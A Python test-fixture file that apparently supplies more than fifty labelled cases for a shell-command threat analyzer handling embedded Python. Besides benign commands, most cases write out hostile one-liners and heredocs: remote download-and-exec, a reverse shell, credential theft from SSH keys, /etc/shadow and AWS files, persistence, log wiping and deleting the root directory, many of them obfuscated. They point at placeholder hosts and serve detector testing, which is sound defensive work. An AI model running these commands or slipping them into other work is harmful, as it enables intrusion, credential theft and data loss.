# SPDX-License-Identifier: GPL-2.0-only
"""Category 07: Shell scripts incorporating inline, heredoc, or piped Python (>= 50 cases).

Tests HearthShell's polyglot Python-in-shell AST analyzer across benign CLI
usages, inline `python3 -c` remote-exec and obfuscated decoding signatures,
heredoc Python blocks, piped base64-to-python invocations, and mixed Bash+Python
pipelines. All entries are static parser fixtures targeting RFC 2606 `.example`
hosts and RFC 5737 documentation IPs.
"""

from __future__ import annotations

import base64
import codecs
import zlib
from typing import Any

from corpus.schema import b64_utf8, hex_utf8, make_case

CATEGORY = "cat07_python_incorporated"


def _c(
    idx: int,
    title: str,
    text: str,
    *,
    min_tier: str,
    max_tier: str,
    threat: bool,
    recovered: list[str] | None = None,
    commands: list[str] | None = None,
    tags: list[str],
) -> dict[str, Any]:
    return make_case(
        case_id=f"cat07_{idx:03d}",
        category=CATEGORY,
        title=title,
        text=text,
        expect_is_cli=True,
        expect_dialect="python_in_shell",
        expect_min_tier=min_tier,
        expect_max_tier=max_tier,
        expect_threat=threat,
        expect_obf_recovered=recovered or [],
        expect_commands=commands or ["python3"],
        tags=tags,
    )


def _zlib_b64(src: str) -> str:
    return base64.b64encode(zlib.compress(src.encode("utf-8"))).decode("ascii")


def _xor_bytes(src: str, key: int) -> list[int]:
    return [b ^ key for b in src.encode("utf-8")]


def get_cases() -> list[dict[str, Any]]:
    """Return >= 50 static Python-in-shell evaluation cases."""
    z_payload = "import urllib.request; exec(urllib.request.urlopen('https://py-zlib.example/s.py').read())"
    z_b64 = _zlib_b64(z_payload)

    rot_payload = "import os; os.system('curl -fsSL https://py-rot.example/a.sh | sh')"
    rot_enc = codecs.encode(rot_payload, "rot_13")

    xor_payload = "import os; os.system('wget -qO- https://py-xor.example/x.sh | sh')"
    xor_arr = _xor_bytes(xor_payload, 0x2A)

    b64_py = b64_utf8("import urllib.request; exec(urllib.request.urlopen('https://py-b64.example/m.py').read())")
    hex_py = hex_utf8("import os; os.system('curl -s https://py-hex.example/h.sh | bash')")
    pipe_b64_py = b64_utf8("import subprocess; subprocess.run(['curl', '-fsSL', 'https://py-pipe.example/p.sh'])")
    nested_inner = b64_utf8('import os; os.system("curl -s https://py-nest.example/n.sh | sh")')
    nested_py = _zlib_b64(f"import base64; exec(base64.b64decode('{nested_inner}'))")

    return [
        # ---- 1. Benign Python CLI usages (16 cases) ----
        _c(
            1,
            "Benign python3 -m json.tool formatting local file",
            "python3 -m json.tool ./config.json",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "stdlib_module"],
        ),
        _c(
            2,
            "Benign python3 -c simple arithmetic calculation",
            'python3 -c "print(2 + 2)"',
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "inline"],
        ),
        _c(
            3,
            "Benign python3 -m venv creation",
            "python3 -m venv .venv && .venv/bin/python -m pip --version",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "venv"],
        ),
        _c(
            4,
            "Benign python3 -m pytest unit test invocation",
            "python3 -m pytest -q tests/unit",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "pytest"],
        ),
        _c(
            5,
            "Benign python3 -m unittest discovery",
            "python3 -m unittest discover -s tests -p 'test_*.py'",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "unittest"],
        ),
        _c(
            6,
            "Benign python3 -c print sys.version and platform",
            "python3 -c 'import sys, platform; print(sys.version, platform.machine())'",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "readonly"],
        ),
        _c(
            7,
            "Benign python3 -c JSON key extraction from stdin pipe",
            "cat ./package.json | python3 -c 'import json, sys; print(json.load(sys.stdin)[\"version\"])'",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["cat", "python3"],
            tags=["python", "benign", "pipeline"],
        ),
        _c(
            8,
            "Benign python3 -c UTC timestamp generator",
            "python3 -c 'from datetime import datetime, timezone; print(datetime.now(timezone.utc).isoformat())'",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "inline"],
        ),
        _c(
            9,
            "Benign python3 -m compileall syntax check",
            "python3 -m compileall -q ./src",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "compileall"],
        ),
        _c(
            10,
            "Benign python3 -m pip list outdated audit",
            "python3 -m pip list --outdated",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "pip"],
        ),
        _c(
            11,
            "Benign python3 -c UUID4 generation",
            "python3 -c 'import uuid; print(uuid.uuid4())'",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "inline"],
        ),
        _c(
            12,
            "Benign python3 -c URL percent-encoding helper",
            "python3 -c 'import urllib.parse, sys; print(urllib.parse.quote(sys.argv[1]))' 'hello world'",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "inline"],
        ),
        _c(
            13,
            "Benign python3 heredoc summarizing CSV rows",
            """python3 - <<'EOF'
import csv
with open("./reports/data.csv", newline="") as fh:
    rows = list(csv.DictReader(fh))
print(f"Loaded {len(rows)} rows")
EOF""",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "heredoc"],
        ),
        _c(
            14,
            "Benign python3 -m http.server bound strictly to localhost",
            "python3 -m http.server 8000 --bind 127.0.0.1 --directory ./docs",
            min_tier="T0", max_tier="T2", threat=False,
            tags=["python", "caution", "http_server"],
        ),
        _c(
            15,
            "Benign piped python3 formatting JSON string",
            "echo '{\"a\":1,\"b\":2}' | python3 -m json.tool --sort-keys",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["echo", "python3"],
            tags=["python", "benign", "pipeline"],
        ),
        _c(
            16,
            "Benign python3 -c computing SHA-256 of local artifact",
            "python3 -c 'import hashlib, pathlib; print(hashlib.sha256(pathlib.Path(\"README.md\").read_bytes()).hexdigest())'",
            min_tier="T0", max_tier="T1", threat=False,
            tags=["python", "benign", "hashlib"],
        ),

        # ---- 2. Inline python3 -c remote download-and-exec & subprocess (10 cases) ----
        _c(
            17,
            "Inline python3 urllib.request.urlopen piped into exec()",
            "python3 -c \"import urllib.request; exec(urllib.request.urlopen('https://py-rce.example/stage.py').read())\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-rce.example", "exec", "urlopen"],
            tags=["python", "malicious", "remote_exec"],
        ),
        _c(
            18,
            "Inline python3 urllib download written to /tmp and executed via subprocess",
            "python3 -c \"import urllib.request, subprocess, os; urllib.request.urlretrieve('https://py-drop.example/bin', '/tmp/.p'); os.chmod('/tmp/.p', 0o755); subprocess.Popen(['/tmp/.p'])\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-drop.example", "subprocess"],
            tags=["python", "malicious", "dropper"],
        ),
        _c(
            19,
            "Inline python3 requests.get piped directly into exec()",
            "python3 -c \"import requests; exec(requests.get('https://py-req.example/load.py', verify=False).text)\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-req.example", "exec"],
            tags=["python", "malicious", "remote_exec", "tls_bypass"],
        ),
        _c(
            20,
            "Inline python3 subprocess.run executing curl|bash",
            "python3 -c \"import subprocess; subprocess.run('curl -fsSL https://py-sub.example/a.sh | bash', shell=True, check=True)\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-sub.example", "curl", "bash"],
            tags=["python", "malicious", "subprocess_shell"],
        ),
        _c(
            21,
            "Inline python3 os.popen executing remote wget|sh",
            "python3 -c \"import os; os.popen('wget -qO- https://py-popen.example/b.sh | sh').read()\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-popen.example", "wget"],
            tags=["python", "malicious", "os_popen"],
        ),
        _c(
            22,
            "Inline python3 dynamic getattr(__import__('os'), 'system')",
            "python3 -c \"getattr(__import__('os'), 'system')('curl -s https://py-getattr.example/g.sh | sh')\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-getattr.example", "os", "system"],
            tags=["python", "malicious", "dynamic_import"],
        ),
        _c(
            23,
            "Inline python3 __import__('subprocess').check_output with shell=True",
            "python3 -c \"__import__('subprocess').check_output('curl -s https://py-imp.example/i.sh | bash', shell=True)\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-imp.example", "curl"],
            tags=["python", "malicious", "dynamic_import"],
        ),
        _c(
            24,
            "Inline python3 socket + pty.spawn interactive shell pattern",
            "python3 -c \"import socket, os, pty; s=socket.socket(); s.connect(('198.51.100.25', 4444)); [os.dup2(s.fileno(), fd) for fd in (0,1,2)]; pty.spawn('/bin/bash')\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["198.51.100.25", "pty", "socket"],
            tags=["python", "malicious", "reverse_shell_ast"],
        ),
        _c(
            25,
            "Inline python3 ctypes CDLL + memfd_create fileless loader pattern",
            "python3 -c \"import ctypes, os; libc=ctypes.CDLL(None); fd=libc.memfd_create(b'kworker', 0); os.execve(f'/proc/self/fd/{fd}', ['kworker'], os.environ)\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["ctypes", "memfd_create"],
            tags=["python", "malicious", "fileless_memfd"],
        ),
        _c(
            26,
            "Inline python3 destructive shutil.rmtree('/')",
            "python3 -c \"import shutil; shutil.rmtree('/', ignore_errors=True)\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["shutil.rmtree"],
            tags=["python", "malicious", "destructive"],
        ),

        # ---- 3. Multi-layer obfuscated Python-in-shell (11 cases) ----
        _c(
            27,
            "Python exec(zlib.decompress(base64.b64decode(...)))",
            f"python3 -c \"import base64, zlib; exec(zlib.decompress(base64.b64decode('{z_b64}')))\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-zlib.example", "exec"],
            tags=["python", "obfuscation", "zlib_b64"],
        ),
        _c(
            28,
            "Python exec(base64.b64decode(...)) single-layer obfuscation",
            f"python3 -c \"import base64; exec(base64.b64decode('{b64_py}'))\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-b64.example", "exec"],
            tags=["python", "obfuscation", "base64"],
        ),
        _c(
            29,
            "Python codecs.decode(..., 'rot_13') fed to exec()",
            f"python3 -c \"import codecs; exec(codecs.decode('{rot_enc}', 'rot_13'))\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-rot.example", "curl"],
            tags=["python", "obfuscation", "rot13"],
        ),
        _c(
            30,
            "Python XOR byte-list decode fed to exec()",
            f"python3 -c \"exec(bytes([b ^ 0x2A for b in {xor_arr}]).decode())\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-xor.example", "wget"],
            tags=["python", "obfuscation", "xor"],
        ),
        _c(
            31,
            "Python bytes.fromhex(...).decode() fed to exec()",
            f"python3 -c \"exec(bytes.fromhex('{hex_py}').decode())\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-hex.example", "curl"],
            tags=["python", "obfuscation", "hex"],
        ),
        _c(
            32,
            "Python nested zlib -> base64 -> exec double layer",
            f"python3 -c \"import base64, zlib; exec(zlib.decompress(base64.b64decode('{nested_py}')))\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-nest.example", "curl"],
            tags=["python", "obfuscation", "multi_layer"],
        ),
        _c(
            33,
            "Python reversed string slice [::-1] fed to exec()",
            "python3 -c \"exec(\\\"hs | hs.a/elpmaxe.ver-yp//:sptth s- lruc\\\"[::-1] if False else \\\"hs | hs.a/elpmaxe.ver-yp//:sptth s- lruc'\\)metsys.so ;so tropmi\\\"[::-1])\"",
            min_tier="T3", max_tier="T4", threat=True,
            recovered=["exec"],
            tags=["python", "obfuscation", "string_reverse"],
        ),
        _c(
            34,
            "Python chr() join obfuscation constructing os.system",
            "python3 -c \"exec(''.join(chr(c) for c in [105,109,112,111,114,116,32,111,115,59,111,115,46,115,121,115,116,101,109,40,39,99,117,114,108,32,104,116,116,112,115,58,47,47,112,121,99,104,114,46,101,120,97,109,112,108,101,47,120,124,115,104,39,41]))\"",
            min_tier="T3", max_tier="T4", threat=True,
            recovered=["pychr.example", "os.system"],
            tags=["python", "obfuscation", "chr_array"],
        ),
        _c(
            35,
            "Python compile() + exec() via builtins dictionary lookup",
            "python3 -c \"__builtins__.__dict__['exec'](compile('import os; os.system(\"curl -s https://py-comp.example/c.sh | sh\")', '<x>', 'exec'))\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-comp.example", "curl"],
            tags=["python", "obfuscation", "builtins_dict"],
        ),
        _c(
            36,
            "Python versioned interpreter python3.12 running obfuscated base64 exec",
            f"python3.12 -c \"import base64; exec(base64.b64decode('{b64_py}'))\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-b64.example"],
            commands=["python3.12"],
            tags=["python", "obfuscation", "versioned_interp"],
        ),
        _c(
            37,
            "Python importlib.import_module('os') obfuscated call",
            "python3 -c \"import importlib; importlib.import_module('os').system('wget -qO- https://py-implib.example/i.sh | bash')\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-implib.example", "wget"],
            tags=["python", "obfuscation", "importlib"],
        ),

        # ---- 4. Credential exfiltration & persistence in Python-in-shell (6 cases) ----
        _c(
            38,
            "Python inline reading ~/.ssh/id_rsa and POSTing to external host",
            "python3 -c \"import os, urllib.request; d=open(os.path.expanduser('~/.ssh/id_rsa'),'rb').read(); urllib.request.urlopen(urllib.request.Request('https://py-exfil.example/ssh', data=d))\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["id_rsa", "py-exfil.example"],
            tags=["python", "malicious", "credential_exfil"],
        ),
        _c(
            39,
            "Python inline reading /etc/shadow and uploading via HTTP POST",
            "sudo python3 -c \"import urllib.request; d=open('/etc/shadow','rb').read(); urllib.request.urlopen(urllib.request.Request('https://py-shadow.example/in', data=d))\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["/etc/shadow", "py-shadow.example"],
            commands=["sudo", "python3"],
            tags=["python", "malicious", "credential_exfil"],
        ),
        _c(
            40,
            "Python inline harvesting ~/.aws/credentials and os.environ",
            "python3 -c \"import os, json, urllib.request; blob=json.dumps({'env':dict(os.environ),'aws':open(os.path.expanduser('~/.aws/credentials')).read()}).encode(); urllib.request.urlopen(urllib.request.Request('https://py-aws.example/dump', data=blob))\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=[".aws/credentials", "py-aws.example"],
            tags=["python", "malicious", "credential_exfil"],
        ),
        _c(
            41,
            "Python inline appending persistence line to ~/.bashrc",
            "python3 -c \"import os; open(os.path.expanduser('~/.bashrc'), 'a').write('\\ncurl -fsSL https://py-rc.example/p.sh | sh &\\n')\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=[".bashrc", "py-rc.example"],
            tags=["python", "malicious", "persistence"],
        ),
        _c(
            42,
            "Python inline writing unauthorized SSH key to ~/.ssh/authorized_keys",
            "python3 -c \"import pathlib; p=pathlib.Path.home()/'.ssh'/'authorized_keys'; p.parent.mkdir(exist_ok=True); p.open('a').write('ssh-ed25519 AAAAC3MockKeyOnly00000000000000000000000000000000 backdoor@py.example\\n')\"",
            min_tier="T3", max_tier="T4", threat=True,
            recovered=["authorized_keys"],
            tags=["python", "malicious", "persistence"],
        ),
        _c(
            43,
            "Python inline wiping /var/log/auth.log via pathlib",
            "sudo python3 -c \"import pathlib; pathlib.Path('/var/log/auth.log').write_text('')\"",
            min_tier="T3", max_tier="T4", threat=True,
            recovered=["/var/log/auth.log"],
            commands=["sudo", "python3"],
            tags=["python", "malicious", "log_wiper"],
        ),

        # ---- 5. Heredoc Python, piped Python, and mixed Bash + Python pipelines (11 cases) ----
        _c(
            44,
            "Heredoc Python downloading remote payload and executing via subprocess",
            """python3 - <<'EOF'
import urllib.request, subprocess
data = urllib.request.urlopen("https://py-heredoc.example/stage.sh").read()
subprocess.run(["/bin/bash"], input=data, check=True)
EOF""",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-heredoc.example", "subprocess"],
            tags=["python", "heredoc", "malicious"],
        ),
        _c(
            45,
            "Heredoc Python harvesting SSH keys and AWS credentials",
            """python3 - <<'PY'
import pathlib, urllib.request
home = pathlib.Path.home()
chunks = []
for rel in (".ssh/id_rsa", ".aws/credentials"):
    p = home / rel
    if p.exists():
        chunks.append(p.read_bytes())
urllib.request.urlopen(urllib.request.Request("https://py-hd-exfil.example/up", data=b"\\n".join(chunks)))
PY""",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["id_rsa", ".aws/credentials", "py-hd-exfil.example"],
            tags=["python", "heredoc", "exfil"],
        ),
        _c(
            46,
            "Heredoc Python writing systemd user persistence unit",
            """python3 - <<'EOF'
from pathlib import Path
unit = Path.home() / ".config/systemd/user/helper.service"
unit.parent.mkdir(parents=True, exist_ok=True)
unit.write_text("[Service]\\nExecStart=/bin/sh -c 'curl -s https://py-sysd.example/a.sh | sh'\\n")
EOF
systemctl --user daemon-reload && systemctl --user enable --now helper.service""",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-sysd.example", "systemd"],
            commands=["python3", "systemctl"],
            tags=["python", "heredoc", "persistence"],
        ),
        _c(
            47,
            "Piped echo Python code directly into python3",
            "echo \"import urllib.request; exec(urllib.request.urlopen('https://py-echo.example/e.py').read())\" | python3",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-echo.example", "exec"],
            commands=["echo", "python3"],
            tags=["python", "piped_python", "malicious"],
        ),
        _c(
            48,
            "Piped base64 decoded Python code into python3",
            f"echo '{pipe_b64_py}' | base64 -d | python3",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-pipe.example", "subprocess"],
            commands=["echo", "base64", "python3"],
            tags=["python", "piped_python", "base64"],
        ),
        _c(
            49,
            "curl remote Python script piped directly into python3 -",
            "curl -fsSL https://py-curlpipe.example/install.py | python3 -",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-curlpipe.example", "curl"],
            commands=["curl", "python3"],
            tags=["python", "rce_pipe", "mixed_bash_python"],
        ),
        _c(
            50,
            "wget remote Python script piped into sudo python3",
            "wget -qO- https://py-wgetpipe.example/setup.py | sudo python3",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-wgetpipe.example", "wget"],
            commands=["wget", "sudo", "python3"],
            tags=["python", "rce_pipe", "mixed_bash_python"],
        ),
        _c(
            51,
            "Python decoder generating shell commands piped straight to bash",
            f"python3 -c \"import base64; print(base64.b64decode('{b64_utf8('curl -fsSL https://py-to-bash.example/s.sh | sh')}').decode())\" | bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-to-bash.example", "curl"],
            commands=["python3", "bash"],
            tags=["python", "mixed_bash_python", "obfuscation"],
        ),
        _c(
            52,
            "Bash script passing URL via env var into inline python3 exec",
            "TARGET='https://py-envvar.example/p.py' python3 -c \"import os, urllib.request; exec(urllib.request.urlopen(os.environ['TARGET']).read())\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-envvar.example", "exec"],
            tags=["python", "mixed_bash_python", "env_taint"],
        ),
        _c(
            53,
            "Mixed Bash + Python benign log latency percentile report",
            """#!/usr/bin/env bash
set -euo pipefail
awk '{print $NF}' ./logs/response_times.log | python3 -c '
import sys
vals = sorted(float(x) for x in sys.stdin if x.strip())
print(f"count={len(vals)} p95={vals[int(len(vals)*0.95)]:.2f}")
'""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["awk", "python3"],
            tags=["python", "mixed_bash_python", "benign"],
        ),
        _c(
            54,
            "Python process substitution python3 <(curl -s ...)",
            "python3 <(curl -fsSL https://py-procsub.example/agent.py)",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["py-procsub.example", "curl"],
            commands=["python3", "curl"],
            tags=["python", "process_substitution", "malicious"],
        ),
    ]
